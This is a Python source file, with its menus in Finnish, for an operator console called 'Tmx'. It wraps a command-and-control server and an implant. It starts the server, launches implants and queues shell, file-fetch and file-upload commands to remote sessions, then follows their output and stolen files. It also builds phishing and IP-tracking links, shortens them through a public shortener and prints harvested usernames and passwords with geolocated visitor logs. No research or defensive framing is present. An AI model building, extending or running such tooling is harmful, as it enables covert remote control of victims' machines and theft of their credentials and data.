#!/usr/bin/env python3
"""Tmx — yksi komento, yksi valikko. Kääre c2_server.pyn ja implant.pyn ympärille."""

import argparse
import json
import os
import secrets
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parent
C2 = os.environ.get("TMX_C2", "http://127.0.0.1:8080").rstrip("/")
PHISH = os.environ.get("TMX_PHISH", "http://127.0.0.1:8081").rstrip("/")
TOKEN = os.environ.get("TMX_TOKEN", "")
BOOTSTRAP = os.environ.get("TMX_BOOTSTRAP", "")
SHORTENER = os.environ.get("TMX_SHORTENER", "https://is.gd/create.php?format=simple&url={url}")

children: list[subprocess.Popen] = []


def color(code: str, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if sys.stdout.isatty() else text


def say(message: str = "") -> None:
    print(message)


def api(path: str, data: dict | None = None, token: str | None = None, timeout: float = 30):
    req = urllib.request.Request(
        C2 + path,
        data=None if data is None else json.dumps(data).encode(),
        method="POST" if data is not None else "GET",
    )
    req.add_header("Authorization", "Bearer " + (token if token is not None else TOKEN))
    if data is not None:
        req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        body = resp.read()
        return json.loads(body) if body else None


def api_or_none(*args, **kwargs):
    try:
        return api(*args, **kwargs)
    except (urllib.error.URLError, urllib.error.HTTPError, TimeoutError, OSError) as exc:
        say(color("31", f"  ei yhteyttä: {exc}"))
        return None


def server_alive() -> bool:
    try:
        api("/api/sessions", timeout=3)
        return True
    except (urllib.error.URLError, urllib.error.HTTPError, TimeoutError, OSError):
        return False


# --- toiminnot -------------------------------------------------------------


def start_server(wait: bool = True) -> None:
    if server_alive():
        say("  palvelin on jo käynnissä")
        return
    env = dict(os.environ)
    env["C2_OPERATOR_TOKEN"] = TOKEN or secrets.token_urlsafe(24)
    env["C2_BOOTSTRAP_KEY"] = BOOTSTRAP or secrets.token_urlsafe(24)
    env["PYTHONUNBUFFERED"] = "1"
    proc = subprocess.Popen([sys.executable, str(ROOT / "c2_server.py")], env=env)
    children.append(proc)
    globals().update(TOKEN=env["C2_OPERATOR_TOKEN"], BOOTSTRAP=env["C2_BOOTSTRAP_KEY"])
    if wait:
        for _ in range(40):
            if server_alive():
                break
            if proc.poll() is not None:
                say(color("31", "  palvelin kaatui heti, katso tuloste yltä"))
                return
            time.sleep(0.25)
    say(f"  konsoli   {C2}/")
    say(f"  phish     {PHISH}/")
    say(f"  token     {TOKEN}")
    say(f"  bootstrap {BOOTSTRAP}")


def start_implant() -> None:
    key = BOOTSTRAP or input("  bootstrap-avain: ").strip()
    label = input("  laitteen nimi [tämä-kone]: ").strip() or "tämä-kone"
    state = Path.home() / ".tmx" / "state.json"
    proc = subprocess.Popen(
        [sys.executable, str(ROOT / "implant.py"), "--url", C2,
         "--key", key, "--label", label, "--state", str(state)]
    )
    children.append(proc)
    say(f"  implantti käynnistetty (pid {proc.pid})")


def show_sessions() -> list[dict]:
    rows = api_or_none("/api/sessions") or []
    if not rows:
        say("  ei istuntoja")
        return []
    say(f"  {'#':>2}  {'laite':<22} {'tila':<10} {'ip':<16} {'nähty'}")
    for index, row in enumerate(rows, 1):
        state = color("32", "yhteydessä") if row["alive"] else color("33", "ei yhteyttä")
        seen = time.strftime("%H:%M:%S", time.localtime(row["last_seen"]))
        queued = f" +{row['queued']} jonossa" if row["queued"] else ""
        say(f"  {index:>2}  {row['label'][:22]:<22} {state:<20} {row['remote']:<16} {seen}{queued}")
    return rows


def pick_session() -> str | None:
    rows = show_sessions()
    if not rows:
        return None
    choice = input("  istunto numero: ").strip()
    try:
        return rows[int(choice) - 1]["id"]
    except (ValueError, IndexError):
        say("  ei sellaista")
        return None


def send_command(session: str | None = None, kind: str | None = None, arg: str | None = None) -> None:
    session = session or pick_session()
    if not session:
        return
    if kind is None:
        say("  1 shell  2 get <polku>  3 put <id> <polku>  4 info  5 sleep <s>  6 exit")
        kinds = {"1": "shell", "2": "get", "3": "put", "4": "info", "5": "sleep", "6": "exit"}
        kind = kinds.get(input("  komento: ").strip(), "shell")
    if arg is None and kind != "info" and kind != "exit":
        arg = input("  argumentti: ").strip()
    result = api_or_none("/api/command", {"session": session, "kind": kind, "arg": arg or ""})
    if result:
        say(f"  jonossa, id {result['id']}")


def follow(session: str | None = None) -> None:
    session = session or pick_session()
    if not session:
        return
    after = 0
    say("  Ctrl-C lopettaa")
    try:
        while True:
            rows = api_or_none(f"/api/results?session={session}&after={after}") or []
            for row in rows:
                after = max(after, row["id"])
                say(color("36", f"\n[cmd {row['cmd_id']}] paluukoodi {row['status']}"))
                if row["stdout"]:
                    say(row["stdout"].rstrip())
                if row["stderr"]:
                    say(color("31", row["stderr"].rstrip()))
                for item in row["files"]:
                    say(f"  tiedosto {item['name']} ({item['size']} B) id {item['id']}")
            time.sleep(0.7)
    except KeyboardInterrupt:
        say("")


def make_link(label: str = "", shorten: bool = False) -> str:
    label = label or input("  kampanjatunniste: ").strip()
    url = f"{PHISH}/h?" + urllib.parse.urlencode({"c": label}) if label else f"{PHISH}/h"
    say(f"  {url}")
    say(f"  html-versio: {url}&html=1" if label else f"  html-versio: {url}?html=1")
    if shorten:
        host = urllib.parse.urlparse(PHISH).hostname or ""
        if host in ("localhost", "127.0.0.1", "::1") or host.startswith(("10.", "192.168.", "172.")):
            say(color("33", "  lyhennin ohitettu: paikallinen osoite ei lyhene (käytä julkista osoitetta)"))
            return url
        try:
            req = urllib.request.Request(SHORTENER.format(url=urllib.parse.quote(url, safe="")))
            with urllib.request.urlopen(req, timeout=8) as resp:
                short = resp.read().decode().strip()
            if short.startswith("http"):
                say(f"  lyhyt: {short}")
            else:
                say(color("33", f"  lyhennin vastasi: {short[:80]}"))
        except (urllib.error.URLError, OSError) as exc:
            say(color("33", f"  lyhennys ei onnistunut: {exc}"))
    return url


def show_hits() -> None:
    rows = api_or_none("/api/hits") or []
    if not rows:
        say("  ei osumia")
        return
    for row in reversed(rows):
        geo = row.get("geo") or {}
        where = " · ".join(
            str(geo[key]) for key in ("city", "country_code", "org") if geo.get(key)
        ) or "ei geo-tietoa"
        say(f"  {row['ts'][11:19]}  {row['ip']:<16} {where}  c={row['label'] or '-'}")


def show_phish() -> None:
    rows = api_or_none("/api/phish") or []
    if not rows:
        say("  ei lähetyksiä")
        return
    for row in reversed(rows):
        say(f"  {row['ts'][11:19]}  {row['ip']:<16} {row['username'] or '?'} / {row['password'] or '?'}")


def show_files() -> None:
    session = pick_session()
    if not session:
        return
    rows = api_or_none(f"/api/files?session={session}") or []
    if not rows:
        say("  ei tiedostoja")
        return
    for row in rows:
        say(f"  {row['id'][:8]}  {row['size']:>10} B  {row['name']}")


MENU = """
 1  käynnistä palvelin
 2  käynnistä implantti tähän koneeseen
 3  istunnot
 4  lähetä komento
 5  seuraa istuntoa
 6  seurantalinkki (IP-osuma)
 7  osumaloki
 8  kalastusloki
 9  tiedostot
 0  lopeta
"""


def menu() -> None:
    actions = {
        "1": start_server,
        "2": start_implant,
        "3": show_sessions,
        "4": send_command,
        "5": follow,
        "6": make_link,
        "7": show_hits,
        "8": show_phish,
        "9": show_files,
    }
    while True:
        say(color("1", f"\nTmx  {C2}"))
        say(MENU)
        try:
            choice = input("> ").strip()
        except (EOFError, KeyboardInterrupt):
            return
        if choice == "0":
            return
        action = actions.get(choice)
        if action is None:
            say("  ?")
            continue
        try:
            action()
        except KeyboardInterrupt:
            say("")


def stop_children() -> None:
    for proc in children:
        if proc.poll() is None:
            proc.terminate()
    for proc in children:
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()
    children.clear()


def main() -> int:
    parser = argparse.ArgumentParser(description="Tmx-valikko")
    sub = parser.add_subparsers(dest="cmd")
    sub.add_parser("run", help="käynnistä palvelin ja avaa valikko")
    sub.add_parser("server", help="käynnistä vain palvelin")
    sub.add_parser("sessions")
    p_send = sub.add_parser("send")
    p_send.add_argument("--session")
    p_send.add_argument("--kind", default="shell")
    p_send.add_argument("--arg", default="")
    p_follow = sub.add_parser("follow")
    p_follow.add_argument("--session")
    p_link = sub.add_parser("link")
    p_link.add_argument("--label", default="")
    p_link.add_argument("--shorten", action="store_true")
    sub.add_parser("hits")
    sub.add_parser("phish")
    p_imp = sub.add_parser("implant")
    p_imp.add_argument("--key", default="")
    p_imp.add_argument("--label", default="tämä-kone")
    args = parser.parse_args()

    try:
        if args.cmd in (None, "run"):
            start_server()
            menu()
        elif args.cmd == "server":
            start_server()
            say("  Ctrl-C lopettaa")
            while True:
                time.sleep(1)
        elif args.cmd == "sessions":
            show_sessions()
        elif args.cmd == "send":
            send_command(args.session, args.kind, args.arg)
        elif args.cmd == "follow":
            follow(args.session)
        elif args.cmd == "link":
            make_link(args.label, args.shorten)
        elif args.cmd == "hits":
            show_hits()
        elif args.cmd == "phish":
            show_phish()
        elif args.cmd == "implant":
            globals()["BOOTSTRAP"] = args.key or BOOTSTRAP
            start_implant()
    except KeyboardInterrupt:
        pass
    finally:
        stop_children()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
